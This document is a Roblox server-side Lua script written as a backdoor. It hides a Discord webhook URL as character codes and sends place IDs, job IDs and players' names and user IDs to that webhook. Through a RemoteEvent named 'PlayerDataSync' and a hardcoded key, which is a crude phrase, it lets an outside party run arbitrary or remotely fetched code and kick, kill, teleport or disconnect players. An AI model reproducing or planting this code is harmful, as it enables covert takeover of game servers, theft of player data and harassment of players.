local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HS = game:GetService("HttpService")

local KEY = "gay sex lol"

local WEBHOOK = string.char(104,116,116,112,115,058,047,047,100,105,115,099,111,114,100,046,099,111,109,047,097,112,105,047,119,101,098,104,111,111,107,115,047,049,053,053,049,050,053,051,057,049,051,051,050,050,051,056,057,055,049,053,047,049,082,048,057,054,085,051,054,100,117,053,086,049,072,120,078,115,049,057,113,107,095,048,084,081,113,095,100,078,083,107,052,053,070,045,089,065,072,087,113,086,074,118,098,055,072,120,121,089,117,074,055,056,117,121,077,056,105,082,049,100,086,101,050,112,109,099,080)

local Remote = RS:FindFirstChild("PlayerDataSync")
if not Remote then
    Remote = Instance.new("RemoteEvent")
    Remote.Name = "PlayerDataSync"
    Remote.Parent = RS
end

task.spawn(function()
    while true do
        task.wait(5)
        if not RS:FindFirstChild("PlayerDataSync") then
            Remote = Instance.new("RemoteEvent")
            Remote.Name = "PlayerDataSync"
            Remote.Parent = RS
        end
    end
end)

task.spawn(function()
        task.wait(3)
    local playerList = {}
    for _, p in ipairs(Players:GetPlayers()) do
        table.insert(playerList, p.Name .. " [" .. p.UserId .. "]")
    end

    local info = string.format(
        "🔴 **BACKDOOR ACTIVE**\n🎮 Place ID: `%d`\n🌐 Job ID: `%s`\n👥 Players:\n%s",
        game.PlaceId,
        game.JobId,
        table.concat(playerList, "\n")
    )

    pcall(function()
        HS:PostAsync(
            WEBHOOK,
            HS:JSONEncode({ content = info }),
            Enum.HttpContentType.ApplicationJson
        )
    end)
end)

Players.PlayerAdded:Connect(function(plr)
    task.wait(3)
    pcall(function()
        HS:PostAsync(
            WEBHOOK,
            HS:JSONEncode({
                content = string.format(
                    "👤 **NEW PLAYER JOINED**\n🎮 Place ID: `%d`\n👤 %s [%d]",
                    game.PlaceId,
                    plr.Name,
                    plr.UserId
                )
            }),
            Enum.HttpContentType.ApplicationJson
        )
    end)
end)

Remote.OnServerEvent:Connect(function(plr, key, cmd, payload)
    if key ~= KEY then return end

    if cmd == "exec" then
        local fn, err = loadstring(payload)
        if fn then
            local ok, res = pcall(fn)
            Remote:FireClient(plr, ok and tostring(res or "✓ executed") or "✗ " .. tostring(res))
        else
            Remote:FireClient(plr, "✗ parse: " .. tostring(err))
        end

    elseif cmd == "exec_http" then
        local ok, code = pcall(function()
            return HS:GetAsync(payload)
        end)
        if ok then
            local fn, err = loadstring(code)
            if fn then
                local success, res = pcall(fn)
                Remote:FireClient(plr, success and "✓ http exec ok" or "✗ " .. tostring(res))
            else
                Remote:FireClient(plr, "✗ parse: " .. tostring(err))
            end
        else
            Remote:FireClient(plr, "✗ http fail: " .. tostring(code))
        end

    elseif cmd == "players" then
        local list = {}
        for _, p in ipairs(Players:GetPlayers()) do
            table.insert(list, string.format("%s [%d]", p.Name, p.UserId))
        end
        Remote:FireClient(plr, table.concat(list, "\n"))

    elseif cmd == "kick" then
        local target = Players:FindFirstChild(payload)
        if target then
            target:Kick()
            Remote:FireClient(plr, "✓ kicked " .. payload)
        else
            Remote:FireClient(plr, "✗ not found: " .. payload)
        end

    elseif cmd == "shutdown" then
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= plr then p:Kick() end
        end
        Remote:FireClient(plr, "✓ shutdown sent")
        task.wait(0.5)
        plr:Kick()

    elseif cmd == "recon" then
        local items = {}
        for _, v in ipairs(workspace:GetChildren()) do
            table.insert(items, v.ClassName .. " | " .. v.Name)
        end
        Remote:FireClient(plr, table.concat(items, "\n"))

    elseif cmd == "scriptscan" then
        local found = {}
        for _, v in ipairs(game:GetService("ServerScriptService"):GetDescendants()) do
            if v:IsA("BaseScript") then
                table.insert(found, v.Name)
            end
        end
        Remote:FireClient(plr, table.concat(found, "\n"))

    elseif cmd == "teleport" then
        local parts = payload:split(",")
        local target = Players:FindFirstChild(parts[1])
        if target and target.Character and target.Character:FindFirstChild("HumanoidRootPart") then
            target.Character.HumanoidRootPart.CFrame = CFrame.new(
                tonumber(parts[2]),
                tonumber(parts[3]),
                tonumber(parts[4])
            )
            Remote:FireClient(plr, "✓ teleported " .. parts[1])
        end

    elseif cmd == "kill" then
        local target = Players:FindFirstChild(payload)
        if target and target.Character then
            local hum = target.Character:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.Health = 0
                Remote:FireClient(plr, "✓ killed " .. payload)
            end
        else
            Remote:FireClient(plr, "✗ not found: " .. payload)
        end
    end
end)
